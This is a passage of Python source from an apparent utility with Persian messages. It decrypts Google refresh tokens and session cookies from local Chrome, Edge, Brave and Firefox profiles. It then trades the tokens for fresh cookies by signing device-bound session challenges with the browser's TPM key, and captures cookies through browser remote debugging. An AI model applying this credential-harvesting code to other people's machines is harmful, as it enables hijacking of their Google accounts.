    info_h = _lbl_ext(b"", b"info_hash", b"", suite_hpke)
    ks_ctx = b"\x00" + psk_h + info_h
    secret = _lbl_ext(shared, b"secret", b"", suite_hpke)
    key = _lbl_exp(secret, b"key", ks_ctx, 16, suite_hpke)
    nonce = _lbl_exp(secret, b"base_nonce", ks_ctx, 12, suite_hpke)
    return AESGCM(key).decrypt(nonce, ct, b"").decode("utf-8")


def _ais_pb_bytes(num: int, val: bytes) -> bytes:
    return _ais_varint((num << 3) | 2) + _ais_varint(len(val)) + val


def _ais_pb_varint(num: int, val: int) -> bytes:
    return _ais_varint(num << 3) + _ais_varint(val)


def _ais_tink_hpke_keyset(pub_bytes: bytes) -> bytes:
    params = (_ais_pb_varint(1, 1) + _ais_pb_varint(2, 1)
              + _ais_pb_varint(3, 1))
    hpke_pk = (_ais_pb_varint(1, 0) + _ais_pb_bytes(2, params)
               + _ais_pb_bytes(3, pub_bytes))
    kd = (_ais_pb_bytes(1, b"type.googleapis.com/google.crypto.tink.HpkePublicKey")
          + _ais_pb_bytes(2, hpke_pk) + _ais_pb_varint(3, 3))
    key = (_ais_pb_bytes(1, kd) + _ais_pb_varint(2, 1)
           + _ais_pb_varint(3, 1) + _ais_pb_varint(4, 3))
    return _ais_pb_varint(1, 1) + _ais_pb_bytes(2, key)


_AIS_NCRYPT_LOCK = threading.Lock()


def _ais_ncrypt_sign_assertion(binding_key: bytes, challenge: str,
                               ephem_pub: bytes) -> str:
    import ctypes
    import struct
    from ctypes import wintypes
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import ec

    ncrypt = ctypes.WinDLL("ncrypt.dll")
    ncrypt.NCryptOpenStorageProvider.argtypes = [
        ctypes.POINTER(ctypes.c_void_p), wintypes.LPCWSTR, wintypes.DWORD]
    ncrypt.NCryptImportKey.argtypes = [
        ctypes.c_void_p, ctypes.c_void_p, wintypes.LPCWSTR, ctypes.c_void_p,
        ctypes.POINTER(ctypes.c_void_p), ctypes.c_void_p, wintypes.DWORD,
        wintypes.DWORD]
    ncrypt.NCryptExportKey.argtypes = [
        ctypes.c_void_p, ctypes.c_void_p, wintypes.LPCWSTR, ctypes.c_void_p,
        ctypes.c_void_p, wintypes.DWORD, ctypes.POINTER(wintypes.DWORD),
        wintypes.DWORD]
    ncrypt.NCryptSignHash.argtypes = [
        ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, wintypes.DWORD,
        ctypes.c_void_p, wintypes.DWORD, ctypes.POINTER(wintypes.DWORD),
        wintypes.DWORD]
    ncrypt.NCryptFreeObject.argtypes = [ctypes.c_void_p]

    b64u = lambda b: base64.urlsafe_b64encode(b).decode("ascii").rstrip("=")
    with _AIS_NCRYPT_LOCK:
        prov = ctypes.c_void_p()
        st = ncrypt.NCryptOpenStorageProvider(
            ctypes.byref(prov), "Microsoft Platform Crypto Provider", 0)
        if st != 0:
            raise OSError("NCryptOpenStorageProvider: %d" % st)
        kh = ctypes.c_void_p()
        try:
            buf = (ctypes.c_ubyte * len(binding_key))(*binding_key)
            st = ncrypt.NCryptImportKey(
                prov, None, "OpaqueKeyBlob", None, ctypes.byref(kh),
                buf, len(binding_key), 0x40)
            if st != 0:
                raise OSError("NCryptImportKey: %d" % st)
            sz = wintypes.DWORD(0)
            st = ncrypt.NCryptExportKey(
                kh, None, "ECCPUBLICBLOB", None, None, 0,
                ctypes.byref(sz), 0)
            if st != 0:
                raise OSError("NCryptExportKey(size): %d" % st)
            out = (ctypes.c_ubyte * sz.value)()
            st = ncrypt.NCryptExportKey(
                kh, None, "ECCPUBLICBLOB", None, out, sz.value,
                ctypes.byref(sz), 0)
            if st != 0:
                raise OSError("NCryptExportKey: %d" % st)
            blob = bytes(out[:sz.value])
            if len(blob) != 72 or struct.unpack("<I", blob[4:8])[0] != 32:
                raise OSError("ECCPUBLICBLOB نامعتبر")
            spki = ec.EllipticCurvePublicNumbers(
                int.from_bytes(blob[8:40], "big"),
                int.from_bytes(blob[40:72], "big"),
                ec.SECP256R1(),
            ).public_key().public_bytes(
                serialization.Encoding.DER,
                serialization.PublicFormat.SubjectPublicKeyInfo,
            )
            h_json = json.dumps(
                {"alg": "ES256", "typ": "jwt",
                 "schema": "DEVICE_BOUND_SESSION_CREDENTIALS_ASSERTION"},
                separators=(",", ":")).encode("utf-8")
            p_json = json.dumps({
                "sub": "77185425430.apps.googleusercontent.com",
                "aud": "https://accounts.google.com/accountmanager",
                "jti": challenge,
                "iss": b64u(hashlib.sha256(spki).digest()),
                "namespace": "TokenBinding",
                "ephemeral_key": {
                    "kty": "type.googleapis.com/google.crypto.tink.EciesAeadHkdfPublicKey",
                    "TinkKeysetPublicKeyInfo": b64u(_ais_tink_hpke_keyset(ephem_pub)),
                },
            }, separators=(",", ":")).encode("utf-8")
            signing_input = (b64u(h_json) + "." + b64u(p_json)).encode("ascii")
            digest = hashlib.sha256(signing_input).digest()
            dbuf = (ctypes.c_ubyte * 32)(*digest)
            ssz = wintypes.DWORD(0)
            st = ncrypt.NCryptSignHash(
                kh, None, dbuf, 32, None, 0, ctypes.byref(ssz), 0x40)
            if st != 0:
                raise OSError("NCryptSignHash(size): %d" % st)
            sout = (ctypes.c_ubyte * ssz.value)()
            st = ncrypt.NCryptSignHash(
                kh, None, dbuf, 32, sout, ssz.value, ctypes.byref(ssz), 0x40)
            if st != 0:
                raise OSError("NCryptSignHash: %d" % st)
            return signing_input.decode("ascii") + "." + b64u(bytes(sout[:ssz.value]))
        finally:
            if kh.value:
                ncrypt.NCryptFreeObject(kh)
            if prov.value:
                ncrypt.NCryptFreeObject(prov)


def _ais_multilogin_cookies(gaia_id: str, refresh_token: str,
                            binding_key: bytes, ua: str,
                            accept_lang: str) -> dict:
    url = ("https://accounts.google.com/oauth/multilogin"
           "?source=ChromiumAccountReconcilorDice&reuseCookies=0")

    def _post_ml(auth_val: str) -> dict:
        hdrs = {
            "Authorization": auth_val,
            "Content-Type": "application/x-www-form-urlencoded",
            "Sec-Fetch-Site": "none",
            "Sec-Fetch-Mode": "no-cors",
            "Sec-Fetch-Dest": "empty",
            "User-Agent": ua,
            "Accept-Language": accept_lang,
        }
        req = urllib.request.Request(url, data=b" ", headers=hdrs, method="POST")
        raw = ""
        for _try in range(2):
            try:
                with urllib.request.urlopen(req, timeout=25) as r:
                    raw = r.read().decode("utf-8", "replace")
                break
            except urllib.error.HTTPError as e:
                raw = e.read().decode("utf-8", "replace")
                break
            except Exception:
                if _try == 0:
                    time.sleep(0.3)
                    continue
                raise
        txt = raw.lstrip()
        if txt.startswith(")]}'"):
            txt = txt[4:].lstrip()
        return json.loads(txt or "{}")

    if not binding_key:
        res = _post_ml(f"MultiBearer {refresh_token}:{gaia_id}")
        if res.get("status") != "OK":
            return {}
        jar = {}
        for c in res.get("cookies") or []:
            if isinstance(c, dict) and c.get("name") and c.get("value"):
                jar[str(c["name"])] = str(c["value"])
        return jar

    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import x25519

    def _multi_oauth(assertion: str) -> str:
        acc = (_ais_pb_bytes(1, gaia_id.encode("utf-8"))
               + _ais_pb_bytes(2, refresh_token.encode("utf-8"))
               + _ais_pb_bytes(3, assertion.encode("utf-8")))
        return "MultiOAuth " + base64.urlsafe_b64encode(
            _ais_pb_bytes(1, acc)).decode("ascii").rstrip("=")

    res1 = _post_ml(_multi_oauth("DBSC_CHALLENGE_IF_REQUIRED"))
    challenge = ""
    for fa in (res1.get("failed_accounts") or []):
        if isinstance(fa, dict):
            ch = ((fa.get("token_binding_retry_response") or {}).get("challenge")
                  or "")
            if ch:
                challenge = str(ch)
                break
    if res1.get("status") != "RETRY" or not challenge:
        return {}

    sk_e = x25519.X25519PrivateKey.generate()
    ephem_pub = sk_e.public_key().public_bytes(
        serialization.Encoding.Raw, serialization.PublicFormat.Raw)
    assertion = _ais_ncrypt_sign_assertion(binding_key, challenge, ephem_pub)
    res2 = _post_ml(_multi_oauth(assertion))
    if res2.get("status") != "OK":
        return {}
    jar = {}
    for c in res2.get("cookies") or []:
        if isinstance(c, dict) and c.get("name") and c.get("value"):
            try:
                jar[str(c["name"])] = _ais_hpke_open(sk_e, str(c["value"]))
            except Exception:
                pass
    return jar


def _ais_win_webdata_accounts(label: str, user_data: str, keys: list) -> tuple:
    import sqlite3
    import tempfile
    from concurrent.futures import ThreadPoolExecutor

    if not keys or not os.path.isdir(user_data):
        return [], set()

    major = "135"
    try:
        lv_path = os.path.join(user_data, "Last Version")
        if os.path.isfile(lv_path):
            with open(lv_path, "r", encoding="utf-8") as f:
                m = re.match(r"(\d+)", f.read().strip())
                if m:
                    major = m.group(1)
    except Exception:
        pass
    ua = (f"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
          f"(KHTML, like Gecko) Chrome/{major}.0.0.0 Safari/537.36")

    try:
        entries = sorted(os.listdir(user_data), key=_ais_natural_key)
    except Exception:
        return [], set()

    tasks = []
    for prof in entries:
        pdir = os.path.join(user_data, prof)
        wd = os.path.join(pdir, "Web Data")
        if not os.path.isdir(pdir) or not os.path.isfile(wd):
            continue
        meta_accs, langs = _ais_chromium_profile_meta(pdir)
        email_by_gaia = {g: em for g, em in meta_accs if g and "@" in em}
        accept_lang = _ais_accept_lang_header(langs)
        tmp = os.path.join(
            tempfile.gettempdir(),
            "ais_wd_%d_%d.sqlite" % (os.getpid(), abs(hash(wd)) % 10 ** 8))
        if not _ais_copy_sqlite(wd, tmp):
            continue
        rows = []
        try:
            con = sqlite3.connect(tmp)
            try:
                rows = con.execute(
                    "SELECT service, encrypted_token, binding_key "
                    "FROM token_service WHERE service LIKE 'AccountId-%'"
                ).fetchall()
            finally:
                con.close()
        except Exception:
            rows = []
        finally:
            for sfx in ("", "-wal", "-shm"):
                try:
                    os.remove(tmp + sfx)
                except OSError:
                    pass
        for svc, et, bk in rows:
            gaia = str(svc or "").replace("AccountId-", "", 1).strip()
            if not gaia or not et:
                continue
            token = ""
            for k in keys:
                try:
                    t = _ais_dec_win(bytes(et), k, strip_v20_hash=False)
                    if t:
                        token = t
                        break
                except Exception:
                    continue
            if not token:
                continue
            email = email_by_gaia.get(gaia) or prof
            tasks.append((prof, email, gaia, token,
                          bytes(bk) if bk else b"", accept_lang))

    if not tasks:
        return [], set()

    def _fetch(item):
        prof, email, gaia, token, bk, al = item
        try:
            jar = _ais_multilogin_cookies(gaia, token, bk, ua, al)
        except Exception:
            return None
        if not all(k in jar for k in ("SAPISID", "__Secure-1PSID")):
            return None
        if "__Secure-3PSID" not in jar:
            return None
        header = "; ".join(f"{k}={v}" for k, v in jar.items())
        return prof, {
            "label": f"{label} — {email}",
            "authuser": 0,
            "cookie": header,
        }

    out = []
    covered_profs = set()
    with ThreadPoolExecutor(max_workers=min(4, len(tasks))) as pool:
        for res in pool.map(_fetch, tasks):
            if res is not None:
                prof, acc = res
                covered_profs.add(prof)
                out.append(acc)
    return out, covered_profs


def _ais_browser_accounts(label: str, user_data: str, keys: list,
                          emails: dict, dec, skip_profiles=None) -> list:
    import sqlite3
    import tempfile
    out = []
    skip = set(skip_profiles or ())
    if not keys:
        return []
    for db in _ais_chromium_dbs(user_data):
        try:
            prof = db
            for _ in range(3):
                prof = os.path.dirname(prof)
                if os.path.dirname(prof) == user_data:
                    prof = os.path.basename(prof)
                    break
            else:
                prof = os.path.basename(os.path.dirname(os.path.dirname(db)))
            if prof in skip:
                continue
            tmp = os.path.join(tempfile.gettempdir(),
                               "ais_ck_%d.sqlite" % (abs(hash(db)) % 10 ** 8))
            if not _ais_copy_sqlite(db, tmp):
                continue
            try:
                con = sqlite3.connect(tmp)
                try:
                    rows = con.execute(
                        "SELECT host_key, name, encrypted_value, value "
                        "FROM cookies WHERE host_key LIKE '%.google.com' "
                        "OR host_key = 'google.com'").fetchall()
                finally:
                    con.close()
            finally:
                for sfx in ("", "-wal", "-shm"):
                    try:
                        os.remove(tmp + sfx)
                    except OSError:
                        pass
            for key in keys:
                jar = {}
                for host, name, ev, val in rows:
                    v = ""
                    if val:
                        v = str(val)
                    elif ev:
                        try:
                            v = dec(bytes(ev), key, str(host or ""))
                        except Exception:
                            continue
                    if v:
                        jar[name] = v
                if not all(k in jar for k in ("SAPISID", "__Secure-1PSID")):
                    continue
                if "__Secure-3PSID" not in jar:
                    continue
                header = "; ".join(f"{k}={v}" for k, v in jar.items())
                if header not in [a["cookie"] for a in out]:
                    out.append({
                        "label": "%s — %s"
                                 % (label, emails.get(prof) or prof),
                        "authuser": 0, "cookie": header})
                break
        except Exception:
            continue
    return out


def _ais_ff_scan_profile(label: str, pdir: str) -> list:
    import sqlite3
    import tempfile
    db = os.path.join(pdir, "cookies.sqlite")
    if not os.path.isfile(db):
        return []
    try:
        tmp = os.path.join(tempfile.gettempdir(),
                           "ais_ff_%d.sqlite" % (abs(hash(db)) % 10 ** 8))
        if not _ais_copy_sqlite(db, tmp):
            return []
        try:
            con = sqlite3.connect(tmp)
            try:
                rows = con.execute(
                    "SELECT name, value FROM moz_cookies "
                    "WHERE host LIKE '%.google.com'").fetchall()
            finally:
                con.close()
        finally:
            for sfx in ("", "-wal", "-shm"):
                try:
                    os.remove(tmp + sfx)
                except OSError:
                    pass
        jar = {str(n): str(v) for n, v in rows if v}
        if not all(k in jar for k in ("SAPISID", "__Secure-1PSID",
                                      "__Secure-3PSID")):
            return []
        header = "; ".join(f"{k}={v}" for k, v in jar.items())
        return [{"label": "%s — %s" % (label, os.path.basename(
            pdir.rstrip("/\\"))), "authuser": 0, "cookie": header}]
    except Exception:
        return []


def _ais_own_ff_accounts() -> list:
    import glob as _glob
    base = os.environ.get("MANGA_AISTUDIO_HOME") or os.path.join(
        os.path.expanduser("~"), ".cache", "manga_waasolver")
    root = os.path.join(base, "browser_profile")
    if not os.path.isdir(root):
        return []
    out = []
    seen = set()
    for pat in (os.path.join(root, "cookies.sqlite"),
                os.path.join(root, "*", "cookies.sqlite"),
                os.path.join(root, "*", "*", "cookies.sqlite")):
        for db in _glob.glob(pat):
            pdir = os.path.dirname(db)
            if pdir in seen:
                continue
            seen.add(pdir)
            out += _ais_ff_scan_profile("مرورگرِ اپ", pdir)
    return out


def _ais_firefox_accounts() -> list:
    import configparser
    system = platform.system()
    if system == "Windows":
        root = os.path.join(os.environ.get("APPDATA", ""),
                            "Mozilla", "Firefox")
    elif system == "Darwin":
        root = os.path.expanduser(
            "~/Library/Application Support/Firefox")
    else:
        root = os.path.expanduser("~/.mozilla/firefox")
    ini = os.path.join(root, "profiles.ini")
    if not os.path.isfile(ini):
        return []
    cp = configparser.ConfigParser()
    try:
        cp.read(ini, encoding="utf-8")
    except Exception:
        return []
    out = []
    for sec in cp.sections():
        if not sec.lower().startswith("profile"):
            continue
        path = cp.get(sec, "Path", fallback="")
        if not path:
            continue
        pdir = os.path.join(root, path) \
            if cp.get(sec, "IsRelative", fallback="1") == "1" else path
        out += _ais_ff_scan_profile("Firefox", pdir)
    return out


def aistudio_system_accounts():
    if _ais_is_android():
        return []
    system = (platform.system() or "").lower()
    if system != "windows":


        return []
    out = []
    if system == "windows":
        local = os.environ.get("LOCALAPPDATA", "")
        cands = []
        if local:
            cands = [
                ("Chrome", os.path.join(local, "Google", "Chrome",
                                        "User Data")),
                ("Edge", os.path.join(local, "Microsoft", "Edge",
                                      "User Data")),
                ("Brave", os.path.join(local, "BraveSoftware",
                                       "Brave-Browser", "User Data")),
                ("Chromium", os.path.join(local, "Chromium", "User Data")),
            ]
        for label, ud in cands:
            if not os.path.isdir(ud):
                continue
            try:
                keys = _ais_chromium_keys_win(ud, label)
            except OSError as e:
                print("[aistudio] %s: %s — از مرورگرِ اپ یا افزونه استفاده کن."
                      % (label, str(e)[:80]))
                continue
            except Exception as e:
                print("[aistudio] %s: %s" % (label, str(e)[:80]))
                continue
            wd_accs, covered = _ais_win_webdata_accounts(label, ud, keys)
            out += wd_accs
            emails = _ais_chromium_emails(ud)
            out += _ais_browser_accounts(label, ud, keys, emails,
                                         _ais_dec_win, skip_profiles=covered)
    try:
        out += _ais_firefox_accounts()
    except Exception:
        pass

    try:
        out += _ais_own_ff_accounts()
    except Exception:
        pass
    uniq = []
    seen = set()
    for a in out:
        if a["cookie"] not in seen:
            seen.add(a["cookie"])
            uniq.append(a)
    return uniq


def _ais_browser_profile_dir() -> str:
    try:
        base = os.environ.get("MANGA_AISTUDIO_HOME") or os.path.join(
            os.path.expanduser("~"), ".cache", "manga_waasolver")
        p = os.path.join(base, "browser_profile")
        return p
    except Exception:
        return ""


def _ais_browser_binaries() -> list:
    system = (platform.system() or "").lower()
    out = []
    if system == "windows":
        seen = set()
        for env in ("PROGRAMFILES", "PROGRAMFILES(X86)",
                    "LOCALAPPDATA"):
            r = os.environ.get(env, "")
            if not r:
                continue
            for exe, sub in (("chrome.exe",
                              os.path.join("Google", "Chrome",
                                           "Application")),
                             ("msedge.exe",
                              os.path.join("Microsoft", "Edge",
                                           "Application")),
                             ("brave.exe",
                              os.path.join("BraveSoftware",
                                           "Brave-Browser", "Application")),
                             ("chrome.exe",
                              os.path.join("Chromium", "Application"))):
                p = os.path.join(r, sub, exe)
                if os.path.isfile(p) and p not in seen:
                    seen.add(p)
                    out.append(p)
    else:
        for n in ("google-chrome", "google-chrome-stable", "chromium",
                  "chromium-browser", "microsoft-edge",
                  "microsoft-edge-stable", "brave-browser", "vivaldi"):
            try:
                import shutil as _sh
                p = _sh.which(n)
            except Exception:
                p = None
            if p and os.path.isfile(p) and p not in out:
                out.append(p)
    return out


class _AisCdp:
    def __init__(self, ws_url: str):
        import base64 as _b64
        import struct as _st
        self._st = _st
        self._b64 = _b64
        self._id = 0
        parts = urllib.parse.urlsplit(ws_url)
        host = parts.hostname or "127.0.0.1"
        port = parts.port or 80
        self.sock = socket.create_connection((host, port), timeout=10)
        key = _b64.b64encode(os.urandom(16)).decode()
        path = parts.path + ("?" + parts.query if parts.query else "")
        req = ("GET %s HTTP/1.1\r\nHost: %s:%d\r\n"
               "Upgrade: websocket\r\nConnection: Upgrade\r\n"
               "Sec-WebSocket-Key: %s\r\nSec-WebSocket-Version: 13\r\n"
               "\r\n" % (path, host, port, key))
        self.sock.sendall(req.encode())
        buf = b""
        while b"\r\n\r\n" not in buf:
            chunk = self.sock.recv(4096)
            if not chunk:
                raise RuntimeError("CDP handshake failed")
            buf += chunk
        if b"101" not in buf.split(b"\r\n", 1)[0]:
            raise RuntimeError("CDP websocket rejected")

    def send(self, obj: dict):
        data = json.dumps(obj, ensure_ascii=False).encode("utf-8")
        head = bytearray([0x81])
        n = len(data)
        mask = os.urandom(4)
        if n < 126:
            head.append(0x80 | n)
        elif n < 65536:
            head.append(0x80 | 126)
            head += self._st.pack(">H", n)
        else:
            head.append(0x80 | 127)
            head += self._st.pack(">Q", n)
        head += mask
        masked = bytes(b ^ mask[i % 4] for i, b in enumerate(data))
        self.sock.sendall(bytes(head) + masked)

    def recv(self, timeout=10.0):
        self.sock.settimeout(timeout)
        buf = b""
        while True:
            head = self._recv_exact(2)
            opcode = head[0] & 0x0F
            n = head[1] & 0x7F
            if n == 126:
                n = self._st.unpack(
                    ">H", self._recv_exact(2))[0]
            elif n == 127:
                n = self._st.unpack(
                    ">Q", self._recv_exact(8))[0]
            if head[1] & 0x80:
                self._recv_exact(4)
            payload = self._recv_exact(n) if n else b""
            if opcode in (0x1, 0x2):
                buf += payload
                if opcode == 0x1:
                    return buf.decode("utf-8", "replace")
            elif opcode == 0x8:
                raise RuntimeError("CDP socket closed")
            elif opcode in (0x9, 0xA):
                continue

    def _recv_exact(self, n: int) -> bytes:
        out = b""
        while len(out) < n:
            chunk = self.sock.recv(n - len(out))
            if not chunk:
                raise RuntimeError("CDP socket closed")
            out += chunk
        return out

    def call(self, method: str, params=None, timeout=30.0):
        self._id += 1
        mid = self._id
        self.send({"id": mid, "method": method,
                   "params": params or {}})
        deadline = time.time() + timeout
        while time.time() < deadline:
            try:
                msg = self.recv(timeout=max(1.0, deadline - time.time()))
            except Exception:
                raise RuntimeError("CDP timeout: %s" % method)
            try:
                obj = json.loads(msg)
            except Exception:
                continue
            if obj.get("id") == mid:
                if "error" in obj:
                    raise RuntimeError("CDP %s: %s"
                                       % (method, obj["error"]))
                return obj.get("result", {})
        raise RuntimeError("CDP timeout: %s" % method)

    def close(self):
        try:
            self.sock.close()
        except Exception:
            pass


def _ais_cdp_page_ws(port: int, timeout=25.0) -> str:
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            req = urllib.request.Request(
                "http://127.0.0.1:%d/json" % port,
                headers={"User-Agent": "Mozilla/5.0"})
            with urllib.request.urlopen(req, timeout=3) as r:
                pages = json.loads(r.read().decode("utf-8", "replace"))
            for p in pages:
                if p.get("type") == "page" and p.get("webSocketDebuggerUrl"):
                    return p["webSocketDebuggerUrl"]
        except Exception:
            pass
        time.sleep(0.5)
    raise RuntimeError("پنجرهٔ دیباگِ مرورگر پیدا نشد")


def _ais_cdp_cookies(cdp) -> dict:
    res = cdp.call("Network.getAllCookies", timeout=15)
    jar = {}
    for c in res.get("cookies", []):
        dom = str(c.get("domain") or "").lower().lstrip(".")
        if dom == "google.com" or dom.endswith(".google.com"):
            name = str(c.get("name") or "")
            val = str(c.get("value") or "")
            if name and val:
                jar[name] = val
    return jar


def _ais_cdp_eval(cdp, expr: str, timeout=20.0):
    res = cdp.call("Runtime.evaluate",
                   {"expression": expr,
                    "returnByValue": True,
                    "awaitPromise": False},
                   timeout=timeout)
    try:
        return res.get("result", {}).get("value")
    except Exception:
        return None


def _ais_cdp_wait_login(cdp, timeout=1800.0, log=print):
    deadline = time.time() + timeout
    while time.time() < deadline:
        jar = _ais_cdp_cookies(cdp)
        if "SAPISID" in jar and ("__Secure-1PSID" in jar
                                or "__Secure-3PSID" in jar):
            return jar
        time.sleep(3.0)
    return {}


def aistudio_browser_login(log=print, url: str = "") -> list:
    if _ais_is_android():
        raise RuntimeError("این قابلیت فقط رویِ PC است.")
    bins = _ais_browser_binaries()
    if not bins:
        raise RuntimeError(
            "کروم/اج/کرومیوم رویِ سیستم پیدا نشد — نصب کن یا از "
            "افزونهٔ کوکی استفاده کن.")
    binary = bins[0]
    profile = _ais_browser_profile_dir()
    os.makedirs(profile, exist_ok=True)
    port = _ais_free_port()
    start_url = url or ("https://accounts.google.com/AddSession?continue="
                        + urllib.parse.quote(_AIS_ORIGIN, safe="") + "&hl=en")
    cmd = [binary,
           "--user-data-dir=" + profile,
           "--remote-debugging-port=" + str(port),
           "--no-first-run", "--no-default-browser-check",
           "--restore-last-session=false",
           "--window-size=1100,860", start_url]
    popen_kw = {}
    if os.name == "nt":
        try:
            popen_kw["creationflags"] = subprocess.CREATE_NO_WINDOW
        except Exception:
            popen_kw = {}
    log("[aistudio] بازکردنِ مرورگر برایِ ورود با جیمیلِ دیگر…")
    proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL,
                            stderr=subprocess.DEVNULL, **popen_kw)
    cdp = None
    try:
        ws = _ais_cdp_page_ws(port)
        cdp = _AisCdp(ws)
        try:
            cdp.call("Network.enable", timeout=10)
        except Exception:
            pass
        try:
            cdp.call("Page.enable", timeout=10)
        except Exception:
            pass
        jar = _ais_cdp_wait_login(cdp, timeout=3600.0, log=log)
        if not jar:
            return []
        log("[aistudio] ورود شناسایی شد — اسکنِ همهٔ جیمیلها…")
        accounts = []
        seen = set()
        base_jar = dict(jar)
        for n in range(10):
            try:
                cdp.call("Page.navigate",
                         {"url": "%s/?authuser=%d" % (_AIS_ORIGIN, n)},
                         timeout=30)
            except Exception:
                break
            time.sleep(6.5)
            cur = _ais_cdp_cookies(cdp)
            if "SAPISID" not in cur:
                if n > 0:
                    break
                continue
            email = None
            for _ in range(6):
                email = _ais_cdp_eval(
                    cdp,
                    "(function(){try{var t=Array.from(document.scripts||[])"
                    ".map(function(s){return s.textContent||''}).join('\\n');"
                    "var m=t.match(/\"oPEP7c\":\"([^\"]+)\"/);"
                    "if(m&&m[1]&&m[1].indexOf('@')>=0)return m[1];"
                    "m=t.match(/[a-zA-Z0-9._%\\-]+@(gmail|googlemail|google)"
                    "\\.com/);return m?m[0]:''}catch(e){return ''}})()")
                if email and "@" in str(email):
                    email = str(email).strip().lower()
                    break
                time.sleep(2.0)
            email = (email or "").strip().lower()
            if email and email in seen:
                break
            if email:
                seen.add(email)
            header = "; ".join("%s=%s" % kv for kv in cur.items())
            accounts.append({
                "label": email or ("حسابِ مرورگر %d" % (n + 1)),
                "authuser": n,
                "cookie": header})
            log("[aistudio] ✔ جیمیلِ %s ثبت شد" % (email or "بی‌نام"))
            if not email and n > 0:
                break
        if not accounts:
            header = "; ".join("%s=%s" % kv for kv in base_jar.items())
            accounts.append({"label": "حسابِ مرورگر",
                              "authuser": 0, "cookie": header})
        return accounts
    finally:
        if cdp is not None:
            try:
                cdp.call("Browser.close", timeout=5)
            except Exception:
                pass
            cdp.close()
        try:
            proc.wait(timeout=5)
        except Exception:
            try:
                proc.terminate()
            except Exception:
                pass
